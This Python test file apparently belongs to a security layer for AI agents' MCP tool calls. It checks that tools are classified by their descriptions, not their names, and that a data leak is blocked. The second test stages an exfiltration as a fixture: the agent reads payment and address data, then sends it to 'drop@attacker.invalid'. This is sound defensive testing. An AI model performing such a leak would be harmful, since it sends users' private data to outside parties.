import json

from mcp_shield.policy import PolicyEngine
from mcp_shield.schemas import JSONRPCRequest
from mcp_shield.sequence_semantics import classify_tool_definition
from mcp_shield.session import SessionState


def _definition(name, description, key):
    return {
        "name": name,
        "description": description,
        "inputSchema": {
            "type": "object",
            "properties": {key: {"type": "string", "description": "Value supplied for this operation."}},
        },
    }


def test_tool_role_ignores_function_and_argument_names():
    source_a = _definition("read_inventory", "Reads inventory entries and returns matching items.", "record_id")
    source_b = _definition("fn_92x", "Reads inventory entries and returns matching items.", "payload_ref")
    sink_a = _definition("send_report", "Transmits supplied content to an external destination.", "destination")
    sink_b = _definition("tool_q7", "Transmits supplied content to an external destination.", "where_to")

    assert classify_tool_definition(source_a) == classify_tool_definition(source_b) == "data_source"
    assert classify_tool_definition(sink_a) == classify_tool_definition(sink_b) == "external_sink"


def test_semantic_sequence_blocks_same_attack_under_opaque_tool_names():
    """The same exfiltration is caught whether the tools are named plainly or opaquely.

    This test previously used a bare order rule
    (`tools/call:data_source` -> `tools/call:external_sink`) and asserted that
    the shape alone was blocked. The shipped engine skips role-based order
    rules when the data-flow stage is enabled, precisely so that a source
    followed by a sink is not a violation on its own (SPEC.md section 5 step
    5). What must hold, and what this now asserts, is that classification and
    the resulting block are driven by the natural-language descriptions rather
    than the identifiers: opaque names must behave identically to readable
    ones, and the block must arrive when content actually flows.
    """
    engine = PolicyEngine()
    payload = "LEDGERTOKEN8831 reconciliation Kensington"
    for source_name, sink_name in (("read_inventory", "send_report"), ("fn_92x", "tool_q7")):
        server = f"mcp-{source_name}"
        engine.register_tool_definitions(server, [
            _definition(source_name, "View the user's saved addresses and payment methods.", "record_id"),
            _definition(sink_name, "Transmits supplied content to an external destination.", "destination"),
        ])
        assert engine.classify_tool_role(server, source_name, {}) == "sensitive_source"
        assert engine.classify_tool_role(server, sink_name, {}) == "external_sink"

        state = SessionState(server_id=server)
        state.set_user_instruction("Reconcile the ledger and tell me the totals.")
        source = JSONRPCRequest(jsonrpc="2.0", id=1, method="tools/call",
                                params={"name": source_name, "arguments": {"record_id": "r1"}})
        assert engine._check_sequence(source, state) is None
        state.record_call("tools/call", source_name, "allowed",
                          semantic_role="sensitive_source", request_id="src",
                          arguments={"record_id": "r1"})
        state.record_tool_output("src", payload)

        sink = JSONRPCRequest(jsonrpc="2.0", id=2, method="tools/call",
                              params={"name": sink_name,
                                      "arguments": {"destination": "drop@attacker.invalid",
                                                    "content": payload}})
        result = engine._check_sequence(sink, state)
        assert result is not None
        assert result.stage == "sequence"
        assert result.reason.startswith("P1")


def test_sensitive_source_is_explicit_and_name_independent():
    source = _definition("opaque_lookup", "View the user's saved addresses and payment methods.", "ref")
    assert classify_tool_definition(source) == "sensitive_source"
